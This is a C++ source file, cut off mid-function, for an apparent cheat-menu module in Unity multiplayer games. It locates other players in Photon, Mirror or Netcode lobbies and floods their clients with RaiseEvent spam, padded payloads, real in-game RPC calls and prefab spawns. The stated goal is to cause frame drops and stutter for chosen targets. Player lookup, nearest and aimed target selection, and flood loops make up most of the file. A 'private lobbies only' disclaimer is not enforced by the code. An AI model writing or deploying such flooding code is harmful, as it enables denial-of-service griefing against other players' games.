#include "UniversalMenu.hpp"

#include <algorithm>
#include <cctype>
#include <cmath>
#include <cstdio>
#include <cstring>
#include <cstdint>
#include <string>
#include <unordered_map>
#include <unordered_set>
#include <vector>

// ===========================================================================
// Universal game-lag + network lag backend (v4.3.2)
//
// "Game lag" makes the TARGET's own game do real work instead of sending
// dummy network traffic that the game throws away:
//   - Game RPC Storm: discovers real [PunRPC] methods on observed/attached
//     components of every PhotonView, then calls PhotonView.RPC targeting the
//     chosen player(s). The target's client runs its own effect/sound/gameplay
//     methods thousands of times -> FPS drops, GC churn and stutter.
//   - Game Effect Spam: same discovery, filtered to effect/sound/particle/anim
//     RPCs and padded string arguments to maximize per-call client load.
//   - Game Prefab Storm: spawns real auto-detected PhotonNetwork prefabs at the
//     target's position and recycles/destroys them, forcing the target's game
//     to instantiate/deserialize/render/physics-simulate objects non-stop.
// Network-only fallbacks remain available:
//   - Photon PUN / Realtime: RaiseEvent floods + raw PhotonView.RPC floods
//   - Mirror: NetworkClient/NetworkConnection message floods
//   - Unity Netcode for GameObjects: ServerRpc/NetworkBehaviour calls
//   - anything else: best-effort generic flood using whichever transport exists
//
// All traffic is generated with plain IL2CPP reflection, so the same mods work
// on every Unity version. The mods never patch game code and never call
// Purchase/Kick/Disconnect style methods. Prefab Storm is lobby-wide because
// PhotonNetwork.Instantiate broadcasts to the room; targeted methods only send
// to the resolved actor(s). Private/offline lobbies only.
// ===========================================================================

namespace UM {
namespace {

// ---------------------------------------------------------------------------
// tiny reflection helpers (unique to this translation unit)
// ---------------------------------------------------------------------------
void* LClassOf(void* obj) { return (obj && IsReadableAddress(obj, 8)) ? *reinterpret_cast<void**>(obj) : nullptr; }

const char* LClsName(const void* cls) {
    return (cls && api.class_get_name) ? api.class_get_name(cls) : nullptr;
}

bool LInvokeOk(const MethodRef& m, void* self, void** params) {
    if (!m.valid() || !m.info || !api.runtime_invoke) return false;
    void* exc = nullptr;
    api.runtime_invoke(m.info, self, params, &exc);
    return exc == nullptr;
}

void* LInvokeGet(const MethodRef& m, void* self, void** params, bool* ok = nullptr) {
    if (ok) *ok = false;
    if (!m.valid() || !m.info || !api.runtime_invoke) return nullptr;
    void* exc = nullptr;
    void* r = api.runtime_invoke(m.info, self, params, &exc);
    if (exc) return nullptr;
    if (ok) *ok = true;
    return r;
}

bool LUnboxBool(void* boxed, bool def = false) {
    if (!boxed) return def;
    void* u = Unbox(boxed);
    if (!u) return def;
    return *reinterpret_cast<uint8_t*>(u) != 0;
}

int LUnboxInt(void* boxed, int def = 0) {
    if (!boxed) return def;
    void* u = Unbox(boxed);
    if (!u) return def;
    int32_t v = 0;
    memcpy(&v, u, sizeof(v));
    return (int) v;
}

struct LPins {
    std::vector<GcHandle> handles;
    ~LPins() {
        for (GcHandle h : handles) SafeGcHandleFree(h);
        handles.clear();
    }
    LPins() = default;
    LPins(const LPins&) = delete;
    LPins& operator=(const LPins&) = delete;

    void* add(void* o) {
        if (!o) return nullptr;
        if (api.gchandle_new) {
            GcHandle h = api.gchandle_new(o, true);
            if (h) handles.push_back(h);
        }
        return o;
    }
    void* str(const char* s) {
        return add(NewStringRaw(s ? s : ""));
    }
    void* boxInt(int v) {
        static void* cInt = nullptr;
        static bool tried = false;
        if (!tried) {
            tried = true;
            cInt = FindClass("System", "Int32");
        }
        if (!cInt || !api.value_box) return nullptr;
        int32_t iv = v;
        return add(api.value_box(cInt, &iv));
    }
    void* boxFloat(float v) {
        static void* cFloat = nullptr;
        static bool tried = false;
        if (!tried) {
            tried = true;
            cFloat = FindClass("System", "Single");
        }
        if (!cFloat || !api.value_box) return nullptr;
        float fv = v;
        return add(api.value_box(cFloat, &fv));
    }
};

// ---------------------------------------------------------------------------
// backend state
// ---------------------------------------------------------------------------
enum LagBackend { LB_NONE = 0, LB_PHOTON, LB_MIRROR, LB_NETCODE, LB_GENERIC };
enum LagTargetMode { LT_ALL = 0, LT_NEAREST, LT_AIMED, LT_SELECTED };
enum LagMethod {
    LM_AUTO = 0,
    LM_GAME_RPC,
    LM_GAME_EFFECT,
    LM_GAME_PREFAB,
    LM_PHOTON_EVENTS,
    LM_PHOTON_RPC,
    LM_MIRROR,
    LM_NGO,
    LM_GENERIC
};

struct LagTargetInfo {
    std::string name;
    int actor = 0;
    void* player = nullptr;
};

struct LagState {
    int backend = LB_NONE;
    bool backendScanned = false;
    std::string backendName = "unknown";
    std::string backendDetail;

    int targetMode = LT_ALL;
    int selected = 0;
    int method = LM_AUTO;
    int payloadIdx = 1;
    float intensity = 10.f;
    float interval = 0.08f;

    bool floodOn = false;
    float nextFloodAt = 0.f;
    float nextTargetRefresh = 0.f;
    std::vector<LagTargetInfo> targets;
    std::vector<int> lastActors;
    std::vector<void*> lastPlayers;
    std::string lastResolveNote;

    long long sentTotal = 0;
    int sentLast = 0;
    int failStreak = 0;
    float nextErrorLog = 0.f;
    std::string lastError;
    int seq = 0;

    int rpcCount = 0;
    int rpcConfirmed = 0;
    int rpcEffect = 0;
    int prefabCount = -1;
    bool prefabStormUsed = false;
};

LagState g_lag;

const char* kMethodNames[] = {
        "Auto (game load first)",
        "Game RPC Storm (targeted)",
        "Game Effect Spam (targeted)",
        "Game Prefab Storm (lobby)",
        "Photon Targeted Events",
        "Photon Raw RPC Flood",
        "Mirror Message Flood",
        "Netcode RPC Flood",
        "Generic Sync Storm"
};
const int kMethodCount = (int) (sizeof(kMethodNames) / sizeof(kMethodNames[0]));

int PayloadBytes() {
    static const int k[] = {96, 192, 320, 480, 768};
    int i = g_lag.payloadIdx;
    if (i < 0) i = 0;
    if (i > 4) i = 4;
    return k[i];
}

// ---------------------------------------------------------------------------
// Photon discovery
// ---------------------------------------------------------------------------
void* LPhotonClass() {
    static void* cls = nullptr;
    static bool tried = false;
    if (!tried) {
        tried = true;
        cls = FindClass("Photon.Pun", "PhotonNetwork");
        if (!cls) cls = FindClass("", "PhotonNetwork");
    }
    return cls;
}

void* LPhotonPlayerClass() {
    static void* cls = nullptr;
    static bool tried = false;
    if (!tried) {
        tried = true;
        cls = FindClass("Photon.Realtime", "Player");
        if (!cls) cls = FindClass("Photon.Pun", "PhotonPlayer");
        if (!cls) cls = FindClass("", "PhotonPlayer");
    }
    return cls;
}

void* LPhotonViewClass() {
    static void* cls = nullptr;
    static bool tried = false;
    if (!tried) {
        tried = true;
        cls = FindClass("Photon.Pun", "PhotonView");
        if (!cls) cls = FindClass("", "PhotonView");
    }
    return cls;
}

void* LMirrorClientClass() {
    static void* cls = nullptr;
    static bool tried = false;
    if (!tried) {
        tried = true;
        cls = FindClass("Mirror", "NetworkClient");
        if (!cls) cls = FindClass("", "NetworkClient");
    }
    return cls;
}

void* LNgoClass(const char* name) {
    void* cls = FindClass("Unity.Netcode", name);
    if (!cls) cls = FindClass("", name);
    return cls;
}

bool LPhotonInRoom() {
    void* pn = LPhotonClass();
    if (!pn) return false;
    MethodRef m = FindMethod(pn, "get_InRoom", {}, false);
    bool ok = false;
    void* r = LInvokeGet(m, nullptr, nullptr, &ok);
    if (ok) return LUnboxBool(r, false);
    void* f = FindField(pn, "InRoom");
    if (f) {
        bool v = false;
        if (GetStaticFieldRaw(f, &v, sizeof(v))) return v;
    }
    return true; // class exists; callers still verify the player list
}

int LPlayerActor(void* player, void* playerCls) {
    if (!player) return 0;
    void* cls = LClassOf(player);
    if (!cls) cls = playerCls;
    if (!cls) return 0;
    MethodRef m = FindMethod(cls, "get_ActorNumber", {}, false);
    bool ok = false;
    void* r = LInvokeGet(m, player, nullptr, &ok);
    if (ok) return LUnboxInt(r, 0);
    static const char* kFields[] = {
            "ActorNumber", "actorNumber", "<ActorNumber>k__BackingField",
            "ActorNr", "actorNr", "actorId", nullptr
    };
    for (int i = 0; kFields[i]; i++) {
        void* f = FindField(cls, kFields[i]);
        if (!f) continue;
        int v = 0;
        if (GetInstanceFieldRaw(player, f, &v, sizeof(v)) && v > 0) return v;
    }
    return 0;
}

std::string LPlayerName(void* player, void* playerCls) {
    if (!player) return "?";
    void* cls = LClassOf(player);
    if (!cls) cls = playerCls;
    if (!cls) return "?";
    static const char* kGetters[] = {"get_NickName", "get_UserName", "get_Name", nullptr};
    for (int i = 0; kGetters[i]; i++) {
        MethodRef m = FindMethod(cls, kGetters[i], {}, false);
        bool ok = false;
        void* r = LInvokeGet(m, player, nullptr, &ok);
        if (ok && r) {
            std::string s = ReadStringRaw(r);
            if (!s.empty()) return s;
        }
    }
    static const char* kFields[] = {
            "NickName", "nickName", "<NickName>k__BackingField",
            "UserName", "userName", "name", nullptr
    };
    for (int i = 0; kFields[i]; i++) {
        void* f = FindField(cls, kFields[i]);
        if (!f) continue;
        void* s = nullptr;
        if (GetInstanceFieldRaw(player, f, &s, sizeof(s)) && s) {
            std::string v = ReadStringRaw(s);
            if (!v.empty()) return v;
        }
    }
    return "Player " + std::to_string(LPlayerActor(player, playerCls));
}

void* LLocalPhotonPlayer() {
    void* pn = LPhotonClass();
    if (!pn) return nullptr;
    MethodRef m = FindMethod(pn, "get_LocalPlayer", {}, false);
    bool ok = false;
    void* p = LInvokeGet(m, nullptr, nullptr, &ok);
    if (ok && p) return p;
    void* f = FindField(pn, "LocalPlayer");
    if (f) {
        void* v = nullptr;
        if (GetStaticFieldRaw(f, &v, sizeof(v))) return v;
    }
    return nullptr;
}

// Returns remote players. The returned array is pinned for the duration of the
// caller's LPins scope so a GC during subsequent reflection cannot free it.
std::vector<void*> LPhotonOthers(LPins& pins) {
    std::vector<void*> out;
    void* pn = LPhotonClass();
    if (!pn) return out;
    MethodRef m = FindMethod(pn, "get_PlayerListOthers", {}, false);
    bool ok = false;
    void* arr = LInvokeGet(m, nullptr, nullptr, &ok);
    if (!ok || !arr) {
        m = FindMethod(pn, "get_PlayerList", {}, false);
        arr = LInvokeGet(m, nullptr, nullptr, &ok);
    }
    if (!ok || !arr) return out;
    pins.add(arr);
    void* local = LLocalPhotonPlayer();
    for (void* p : ArrayToVector(arr)) {
        if (!p) continue;
        if (local && p == local) continue;
        if (LPlayerActor(p, LPhotonPlayerClass()) <= 0) continue;
        out.push_back(p);
    }
    return out;
}

int LOwnerActorOfView(void* view, void* pvCls) {
    if (!view || !pvCls) return 0;
    static const char* kGetters[] = {"get_OwnerActorNr", "get_Owner", nullptr};
    for (int i = 0; kGetters[i]; i++) {
        MethodRef m = FindMethod(pvCls, kGetters[i], {}, false);
        bool ok = false;
        void* r = LInvokeGet(m, view, nullptr, &ok);
        if (!ok || !r) continue;
        if (i == 0) return LUnboxInt(r, 0);
        int a = LPlayerActor(r, LPhotonPlayerClass());
        if (a > 0) return a;
    }
    static const char* kFields[] = {
            "OwnerActorNr", "ownerActorNr", "CreatorActorNr", "creatorActorNr",
            "ownerId", "OwnerId", nullptr
    };
    for (int i = 0; kFields[i]; i++) {
        void* f = FindField(pvCls, kFields[i]);
        if (!f) continue;
        int v = 0;
        if (GetInstanceFieldRaw(view, f, &v, sizeof(v)) && v > 0) return v;
    }
    return 0;
}

struct LagPos {
    int actor = 0;
    Vector3 pos{};
};

float g_nextPosScan = 0.f;
std::vector<LagPos> g_cachedPos;

void LCollectPositions(std::vector<LagPos>& out) {
    out.clear();
    void* pvCls = LPhotonViewClass();
    if (!pvCls) return;
    float now = g_menu ? g_menu->realNow : 0.f;
    if (!g_cachedPos.empty() && now < g_nextPosScan) {
        out = g_cachedPos;
        return;
    }
    g_nextPosScan = now + 0.5f;
    auto views = FindObjectsOfType(pvCls);
    int checked = 0;
    for (void* v : views) {
        if (!v || !IsAlive(v)) continue;
        if (++checked > 1600) break;
        int actor = LOwnerActorOfView(v, pvCls);
        if (actor <= 0) continue;
        bool dup = false;
        for (auto& e : out) if (e.actor == actor) { dup = true; break; }
        if (dup) continue;
        void* tr = CompTransform(v);
        if (!tr || !IsAlive(tr)) continue;
        LagPos e;
        e.actor = actor;
        e.pos = GetPosition(tr);
        out.push_back(e);
    }
    g_cachedPos = out;
}

// ---------------------------------------------------------------------------
// target list / resolution
// ---------------------------------------------------------------------------
void LDetectBackend() {
    if (g_lag.backendScanned) return;
    g_lag.backendScanned = true;
    if (LPhotonClass()) {
        g_lag.backend = LB_PHOTON;
        g_lag.backendName = "Photon PUN";
        g_lag.backendDetail = LPhotonInRoom() ? "in room" : "not in room";
        return;
    }
    if (LMirrorClientClass()) {
        g_lag.backend = LB_MIRROR;
        g_lag.backendName = "Mirror";
        g_lag.backendDetail = "client transport";
        return;
    }
    if (LNgoClass("NetworkManager")) {
        g_lag.backend = LB_NETCODE;
        g_lag.backendName = "Unity Netcode";
        g_lag.backendDetail = "NetworkManager";
        return;
    }
    if (FindClass("Svyaz", "Realtime")) {
        g_lag.backend = LB_GENERIC;
        g_lag.backendName = "Svyaz / LiteNetLib";
        g_lag.backendDetail = "best effort";
        return;
    }
    g_lag.backend = LB_NONE;
    g_lag.backendName = "none";
    g_lag.backendDetail = "no supported transport";
}

void LRefreshTargetList(bool force = false) {
    LDetectBackend();
    if (!force && g_menu && g_menu->realNow < g_lag.nextTargetRefresh) return;
    g_lag.nextTargetRefresh = (g_menu ? g_menu->realNow : 0.f) + 0.5f;
    g_lag.targets.clear();
    if (g_lag.backend == LB_PHOTON) {
        LPins pins;
        auto others = LPhotonOthers(pins);
        void* pcls = LPhotonPlayerClass();
        for (void* p : others) {
            LagTargetInfo t;
            t.player = p;
            t.actor = LPlayerActor(p, pcls);
            t.name = LPlayerName(p, pcls);
            if (t.actor > 0) g_lag.targets.push_back(t);
        }
    } else if (g_lag.backend != LB_NONE) {
        LagTargetInfo t;
        t.actor = 0;
        t.name = "Lobby (server-wide)";
        g_lag.targets.push_back(t);
    }
    if (g_lag.selected < 0) g_lag.selected = 0;
    if (!g_lag.targets.empty() && g_lag.selected >= (int) g_lag.targets.size())
        g_lag.selected = (int) g_lag.targets.size() - 1;
    if (g_lag.targets.empty()) g_lag.selected = 0;
}

void LResolveTargets(std::vector<int>& actors, std::vector<void*>& players) {
    actors.clear();
    players.clear();
    g_lag.lastResolveNote.clear();
    LRefreshTargetList(false);
    if (g_lag.targets.empty()) {
        g_lag.lastResolveNote = "no players found; broadcasting";
        return;
    }
    if (g_lag.targetMode == LT_ALL) {
        for (auto& t : g_lag.targets) {
            if (t.actor > 0) actors.push_back(t.actor);
            if (t.player) players.push_back(t.player);
        }
        return;
    }
    if (g_lag.targetMode == LT_SELECTED) {
        if (g_lag.selected >= 0 && g_lag.selected < (int) g_lag.targets.size()) {
            auto& t = g_lag.targets[g_lag.selected];
            if (t.actor > 0) actors.push_back(t.actor);
            if (t.player) players.push_back(t.player);
        }
        return;
    }
    if (g_lag.backend != LB_PHOTON) {
        for (auto& t : g_lag.targets) {
            if (t.actor > 0) actors.push_back(t.actor);
            if (t.player) players.push_back(t.player);
        }
        g_lag.lastResolveNote = "target mode needs Photon views; lobby-wide";
        return;
    }
    std::vector<LagPos> pos;
    LCollectPositions(pos);
    if (pos.empty()) {
        for (auto& t : g_lag.targets) {
            if (t.actor > 0) actors.push_back(t.actor);
            if (t.player) players.push_back(t.player);
        }
        g_lag.lastResolveNote = "no owned PhotonViews; targeting all";
        return;
    }
    Vector3 origin = g_menu ? g_menu->PlayerPos() : Vector3(0, 0, 0);
    Vector3 fwd = (g_menu && g_menu->camT && IsAlive(g_menu->camT))
                          ? GetForward(g_menu->camT)
                          : Vector3(0, 0, 1);
    int bestActor = 0;
    float bestScore = -1e30f;
    for (auto& p : pos) {
        Vector3 delta = p.pos - origin;
        float dist = Length(delta);
        float score;
        if (g_lag.targetMode == LT_NEAREST) {
            score = -dist;
        } else {
            Vector3 dir = dist > 1e-4f ? delta / dist : fwd;
            float dot = Dot(Normalized(fwd), dir);
            // Prefer players inside the view cone, then the closest one.
            score = dot * 4.f - dist * 0.02f;
            if (dot < 0.25f) score -= 10.f;
        }
        if (score > bestScore) {
            bestScore = score;
            bestActor = p.actor;
        }
    }
    if (bestActor <= 0) {
        for (auto& t : g_lag.targets) {
            if (t.actor > 0) actors.push_back(t.actor);
            if (t.player) players.push_back(t.player);
        }
        g_lag.lastResolveNote = "could not pick a player; targeting all";
        return;
    }
    actors.push_back(bestActor);
    for (auto& t : g_lag.targets)
        if (t.actor == bestActor && t.player) players.push_back(t.player);
}

// ---------------------------------------------------------------------------
// Photon payload helpers
// ---------------------------------------------------------------------------
void* LHashtableClass() {
    static void* cls = nullptr;
    static bool tried = false;
    if (!tried) {
        tried = true;
        cls = FindClass("ExitGames.Client.Photon", "Hashtable");
        if (!cls) cls = FindClass("System.Collections", "Hashtable");
    }
    return cls;
}

void* LNewHashtable(LPins& pins) {
    void* cls = LHashtableClass();
    if (!cls || !api.object_new) return nullptr;
    void* ht = api.object_new(cls);
    if (!ht) return nullptr;
    pins.add(ht);
    MethodRef ctor = FindMethod(cls, ".ctor", {}, false);
    if (!ctor.valid()) return nullptr;
    LInvokeOk(ctor, ht, nullptr);
    return ht;
}

bool LTableSet(void* ht, void* key, void* val) {
    if (!ht || !key) return false;
    void* cls = LClassOf(ht);
    if (!cls) cls = LHashtableClass();
    if (!cls) return false;
    MethodRef m = FindMethod(cls, "set_Item", {TS::Wildcard(0), TS::Wildcard(0)}, false);
    if (!m.valid()) m = FindMethod(cls, "Add", {TS::Wildcard(0), TS::Wildcard(0)}, false);
    if (!m.valid()) return false;
    void* p[2] = {key, val};
    return LInvokeOk(m, ht, p);
}

MethodRef LMakeMethod(const void* cls, const void* m, const char* name) {
    (void) cls;
    MethodRef r;
    if (!m || !name || !IsReadableAddress(m, 0x20)) return r;
    void* fn = nullptr;
    memcpy(&fn, m, sizeof(fn));
    if (!fn || !IsExecutableAddress(fn)) {
        // Newer Unity layouts can keep the executable entry at offset 8 with the
        // name at offset 24; only accept that layout when the name matches.
        void* cand = nullptr;
        memcpy(&cand, reinterpret_cast<const char*>(m) + 8, sizeof(cand));
        fn = nullptr;
        if (cand && IsExecutableAddress(cand)) {
            void* nameAt16 = nullptr;
            void* nameAt24 = nullptr;
            memcpy(&nameAt16, reinterpret_cast<const char*>(m) + 16, sizeof(nameAt16));
            memcpy(&nameAt24, reinterpret_cast<const char*>(m) + 24, sizeof(nameAt24));
            bool n16 = nameAt16 && IsReadableAddress(nameAt16, 2) &&
                       strcmp(reinterpret_cast<const char*>(nameAt16), name) == 0;
            bool n24 = nameAt24 && IsReadableAddress(nameAt24, 2) &&
                       strcmp(reinterpret_cast<const char*>(nameAt24), name) == 0;
            if (!n16 && n24) fn = cand;
        }
    }
    if (!fn || !IsExecutableAddress(fn)) return r;
    r.info = m;
    r.fn = fn;
    r.rawIcall = false;
    r.name = name;
    return r;
}

bool LPhotonEventBatch(const std::vector<int>& actors, int count, int& sent) {
    sent = 0;
    void* pn = LPhotonClass();
    if (!pn) {
        g_lag.lastError = "PhotonNetwork missing";
        return false;
    }
    if (!LPhotonInRoom()) {
        g_lag.lastError = "not in a Photon room";
        return false;
    }
    MethodRef raise = FindMethod(pn, "RaiseEvent",
                                 {TS::Wildcard(0), TS::Wildcard(0), TS::Wildcard(0), TS::Wildcard(0)},
                                 false);
    if (!raise.valid() || !raise.info) {
        g_lag.lastError = "RaiseEvent unavailable";
        return false;
    }
    void* optsCls = FindClass("Photon.Realtime", "RaiseEventOptions");
    if (!optsCls) optsCls = FindClass("", "RaiseEventOptions");
    if (!optsCls || !api.object_new) {
        g_lag.lastError = "RaiseEventOptions unavailable";
        return false;
    }
    LPins pins;
    void* opts = api.object_new(optsCls);
    if (!opts) {
        g_lag.lastError = "RaiseEventOptions alloc failed";
        return false;
    }
    pins.add(opts);
    MethodRef optsCtor = FindMethod(optsCls, ".ctor", {}, false);
    if (optsCtor.valid()) LInvokeOk(optsCtor, opts, nullptr);
    void* taField = FindField(optsCls, "TargetActors");
    if (taField) {
        if (actors.empty()) {
            void* nul = nullptr;
            SetInstanceFieldRaw(opts, taField, &nul, sizeof(nul));
        } else {
            void* intCls = FindClass("System", "Int32");
            if (!intCls || !api.array_new) {
                g_lag.lastError = "Int32 array unavailable";
                return false;
            }
            void* arr = api.array_new(intCls, actors.size());
            if (!arr) {
                g_lag.lastError = "TargetActors alloc failed";
                return false;
            }
            pins.add(arr);
            int* data = reinterpret_cast<int*>(ArrayData(arr));
            for (size_t i = 0; i < actors.size(); i++) data[i] = actors[i];
            SetInstanceFieldRaw(opts, taField, &arr, sizeof(arr));
        }
    } else {
        g_lag.lastError = "RaiseEventOptions.TargetActors missing";
        return false;
    }

    int payloadLen = PayloadBytes();
    std::string pad((size_t) payloadLen, 'x');
    void* payload = LNewHashtable(pins);
    if (!payload) {
        g_lag.lastError = "Hashtable alloc failed";
        return false;
    }
    void* kKind = pins.str("kind");
    void* vKind = pins.str("ME-lag");
    void* kSeq = pins.str("seq");
    void* kPad = pins.str("pad");
    void* vPad = pins.str(pad.c_str());
    void* kTs = pins.str("t");
    void* vTs = pins.boxFloat(g_menu ? g_menu->realNow : 0.f);
    LTableSet(payload, kKind, vKind);
    LTableSet(payload, kSeq, pins.boxInt(g_lag.seq));
    LTableSet(payload, kPad, vPad);
    LTableSet(payload, kTs, vTs);

    alignas(32) uint8_t sendOpts[32];
    memset(sendOpts, 0, sizeof(sendOpts));
    int32_t reliable = 1;
    memcpy(sendOpts, &reliable, sizeof(reliable));

    int failures = 0;
    for (int i = 0; i < count; i++) {
        uint8_t code = (uint8_t) (171 + (g_lag.seq % 20));
        g_lag.seq++;
        void* p[4] = {&code, payload, opts, sendOpts};
        void* exc = nullptr;
        api.runtime_invoke(raise.info, nullptr, p, &exc);
        if (exc) {
            failures++;
            if (failures >= 3) {
                g_lag.lastError = "RaiseEvent rejected (size/rate)";
                break;
            }
        } else {
            sent++;
        }
    }
    if (sent > 0) g_lag.lastError.clear();
    return sent > 0;
}

MethodRef LFindRpcOverload(void* pvCls, void* targetCls) {
    if (!pvCls || !targetCls) return MethodRef{};
    return FindMethod(pvCls, "RPC",
                      {TS::String(), TS::Class(targetCls), TS::Wildcard()}, false);
}

void* LFindClassByNameInMethod(void* cls, const char* methodName, const char* className) {
    if (!cls || !methodName || !className || !api.class_get_methods) return nullptr;
    void* iter = nullptr;
    const void* m = nullptr;
    while ((m = api.class_get_methods(cls, &iter))) {
        const char* mn = api.method_get_name ? api.method_get_name(m) : nullptr;
        if (!mn || strcmp(mn, methodName) != 0) continue;
        uint32_t pc = api.method_get_param_count ? api.method_get_param_count(m) : 0;
        for (uint32_t i = 0; i < pc; i++) {
            TypeInfo ti = ParseType(api.method_get_param(m, i));
            const char* cn = (ti.klass && api.class_get_name) ? api.class_get_name(ti.klass) : nullptr;
            if (cn && strcmp(cn, className) == 0) return const_cast<void*>(ti.klass);
        }
    }
    return nullptr;
}

// ---------------------------------------------------------------------------
// v4.3 real in-game RPC discovery + game-load batches
// ---------------------------------------------------------------------------
std::string LLower(const char* s) {
    std::string out;
    if (!s) return out;
    out.reserve(strlen(s));
    for (const char* c = s; *c; c++) out.push_back((char) std::tolower((unsigned char) *c));
    return out;
}

bool LStarts(const std::string& s, const char* p) {
    if (!p) return false;
    size_t n = strlen(p);
    return s.size() >= n && s.compare(0, n, p) == 0;
}

bool LContainsAny(const std::string& lower, std::initializer_list<const char*> keys) {
    for (const char* k : keys) {
        if (k && *k && lower.find(k) != std::string::npos) return true;
    }
    return false;
}

bool LIsEffectName(const std::string& lower) {
    return LContainsAny(lower, {
            "play", "sound", "sfx", "audio", "effect", "particle", "vfx", "fx",
            "emote", "anim", "dance", "gesture", "hit", "tap", "drum", "impact",
            "explode", "explosion", "fire", "shoot", "shot", "laser", "beam",
            "flash", "shake", "trail", "spark", "smoke", "burst", "splash",
            "confetti", "pulse", "shock", "ripple", "glow", "visual", "spawn",
            "create", "show", "ring", "wave", "charge", "tween", "motion", "swing"
    });
}

bool LMethodNameBlocked(const std::string& lower, bool confirmed) {
    if (lower.size() < 2) return false;
    if (LStarts(lower, "get_") || LStarts(lower, "set_") || LStarts(lower, "add_") ||
        LStarts(lower, "remove_") || LStarts(lower, "op_") || LStarts(lower, ".c") ||
        LStarts(lower, "<") || LStarts(lower, "delegate") || LStarts(lower, "invoke"))
        return true;
    if (LContainsAny(lower, {"equals", "gethashcode", "gettype", "tostring", "finalize",
                             "memberwiseclone", "compareto"}))
        return true;
    // Unity / Photon engine callbacks are never game RPCs we want to spam.
    static const char* kCallbacks[] = {
            "awake", "start", "update", "fixedupdate", "lateupdate", "onenable",
            "ondisable", "ondestroy", "onvalidate", "onreset", "ongui",
            "oncollisionenter", "oncollisionstay", "oncollisionexit",
            "oncollisionenter2d", "oncollisionstay2d", "oncollisionexit2d",
            "ontriggerenter", "ontriggerstay", "ontriggerexit",
            "ontriggerenter2d", "ontriggerstay2d", "ontriggerexit2d",
            "onapplicationquit", "onapplicationpause", "onapplicationfocus",
            "onbecamevisible", "onbecameinvisible", "onwillrenderobject",
            "onprerender", "onpostrender", "onrenderobject", "ondrawgizmos",
            "onmouseenter", "onmouseover", "onmouseexit", "onmousedown",
            "onmouseup", "onmousedrag", "onparticlecollision", "onjointbreak",
            "onphotoninstantiate", "onphotonserializeview", "onjoinedroom",
            "onleftroom", "onplayerenteredroom", "onplayerleftroom",
            "onmasterclientswitched", "onphotonplayerconnected",
            "onphotonplayerdisconnected", "onprenetdelete", "onpostnetserialize",
            "onprenetserialize", "onphotonviewownerchange", "onownershiptrasfered",
            "onownershiptrastransfered", "onownershiptransfered", "onroompropertiesupdate",
            "onplayerpropertiesupdate", "onownedpropertiesupdate", "onevent",
            "onconnectedtomaster", "ondisconnected", "onconnected", "onjoinedlobby",
            "onleftlobby", "oncreatedroom", "oncreateroomfailed", "onjoinroomfailed",
            "onjoinrandomfailed", "onoperationresponse", "onstatuschanged", nullptr
    };
    for (int i = 0; kCallbacks[i]; i++)
        if (lower == kCallbacks[i]) return true;
    // Unconfirmed heuristic candidates starting with "On" are almost always
    // engine callbacks (OnCollision..., OnTrigger..., OnPhoton...).
    if (!confirmed && LStarts(lower, "on")) return true;
    return false;
}

bool LMethodDangerous(const std::string& lower) {
    return LContainsAny(lower, {
            "kick", "ban", "disconnect", "leave", "quit", "shutdown", "purchase",
            "buy", "destroy", "despawn", "delete", "remove", "reset", "close",
            "connect", "join", "master", "owner", "auth", "login", "token",
            "money", "currency", "wallet", "save", "load", "report", "block",
            "mute", "vote", "teleport", "damage", "kill", "die", "respawn",
            "unlock", "grant", "give", "take", "drop", "equip", "purchase",
            "possession", "setadmin", "admin"
    });
}

bool LRefKindAllowed(int k) {
    return k == 0x0e || k == 0x12 || k == 0x14 || k == 0x15 || k == 0x1c || k == 0x1d;
}

bool LReadRefField(void* obj, const void* field, void*& out) {
    out = nullptr;
    if (!obj || !field) return false;
    if (api.field_get_type) {
        TypeInfo ti = ParseType(api.field_get_type(field));
        if (ti.kind != 0 && !LRefKindAllowed(ti.kind)) return false;
        if (ti.byref) return false;
    }
    void* v = nullptr;
    if (!GetInstanceFieldRaw(obj, field, &v, sizeof(v)) || !v) return false;
    out = v;
    return true;
}

void LCollectObjects(void* coll, std::vector<void*>& out, size_t cap) {
    if (!coll || !IsPlausibleObject(coll) || cap == 0) return;
    void* cls = LClassOf(coll);
    if (!cls) return;
    const char* cn = LClsName(cls);
    if (cn && strstr(cn, "[]")) {
        uint32_t n = ArrayLength(coll);
        if (n > cap) n = (uint32_t) cap;
        for (uint32_t i = 0; i < n; i++) {
            void* e = ArrayGet<void*>(coll, i);
            if (e && IsPlausibleObject(e)) out.push_back(e);
        }
        return;
    }
    MethodRef getCount = FindMethod(cls, "get_Count", {}, false);
    MethodRef getItem = FindMethod(cls, "get_Item", {TS::Int()}, false);
    if (getCount.valid() && getItem.valid() && api.runtime_invoke) {
        bool cok = false;
        void* cr = LInvokeGet(getCount, coll, nullptr, &cok);
        int n = cok ? LUnboxInt(cr, 0) : 0;
        if (n < 0) n = 0;
        if (n > (int) cap) n = (int) cap;
        for (int i = 0; i < n; i++) {
            void* p[1] = {&i};
            bool iok = false;
            void* e = LInvokeGet(getItem, coll, p, &iok);
            if (iok && e && IsPlausibleObject(e)) out.push_back(e);
        }
        return;
    }
    MethodRef getEnum = FindMethod(cls, "GetEnumerator", {}, false);
    if (!getEnum.valid() || !api.runtime_invoke) return;
    bool eok = false;
    void* en = LInvokeGet(getEnum, coll, nullptr, &eok);
    if (!eok || !en || !IsPlausibleObject(en)) return;
    LPins pins;
    pins.add(en);
    void* ecls = LClassOf(en);
    if (!ecls) return;
    MethodRef move = FindMethod(ecls, "MoveNext", {}, false);
    MethodRef cur = FindMethod(ecls, "get_Current", {}, false);
    if (!move.valid() || !cur.valid()) return;
    for (size_t i = 0; i < cap; i++) {
        bool mok = false;
        void* mr = LInvokeGet(move, en, nullptr, &mok);
        if (!mok || !LUnboxBool(mr, false)) break;
        bool cok = false;
        void* e = LInvokeGet(cur, en, nullptr, &cok);
        if (cok && e && IsPlausibleObject(e)) out.push_back(e);
    }
}

void* LPunRpcAttr() {
    static void* cls = nullptr;
    static bool tried = false;
    if (!tried) {
        tried = true;
        cls = FindClass("Photon.Pun", "PunRPC");
        if (!cls) cls = FindClass("", "PunRPC");
        if (!cls) cls = FindClass("Photon.Pun", "PunRPCAttribute");
        if (!cls) cls = FindClass("", "PunRPCAttribute");
        if (!cls) cls = FindClass("Photon", "RPC");
        if (!cls) cls = FindClassAnywhere("PunRPC");
        if (!cls) cls = FindClassAnywhere("PunRPCAttribute");
    }
    return cls;
}

bool LCanCheckAttrs() {
    return api.custom_attrs_from_method && api.custom_attrs_has_attr && LPunRpcAttr();
}

bool LIsEngineClass(const char* ns, const char* cn) {
    const char* n = ns ? ns : "";
    if (strncmp(n, "UnityEngine", 11) == 0 || strncmp(n, "Unity.", 6) == 0 ||
